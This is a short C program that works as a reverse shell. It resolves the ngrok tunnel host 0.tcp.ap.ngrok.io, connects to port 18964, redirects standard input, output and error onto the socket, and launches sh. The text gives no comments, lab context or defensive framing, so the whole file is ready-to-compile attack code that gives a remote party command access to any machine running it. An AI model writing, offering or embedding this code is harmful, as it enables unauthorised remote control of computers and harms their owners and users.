#include <stdio.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <netdb.h>
#include <string.h>

int main(void){
    int port = 18964;
    const char *hostname = "0.tcp.ap.ngrok.io";

    struct hostent *host = gethostbyname(hostname);
    if (host == NULL) {
        perror("gethostbyname");
        exit(1);
    }

    int sockt = socket(AF_INET, SOCK_STREAM, 0);

    struct sockaddr_in revsockaddr;
    revsockaddr.sin_family = AF_INET;
    revsockaddr.sin_port = htons(port);
    revsockaddr.sin_addr = *((struct in_addr *)host->h_addr);

    if (connect(sockt, (struct sockaddr *)&revsockaddr, sizeof(revsockaddr)) < 0) {
        perror("connect");
        exit(1);
    }

    dup2(sockt, 0);
    dup2(sockt, 1);
    dup2(sockt, 2);

    char * const argv[] = {"sh", NULL};
    execvp("sh", argv);

    return 0;       
}
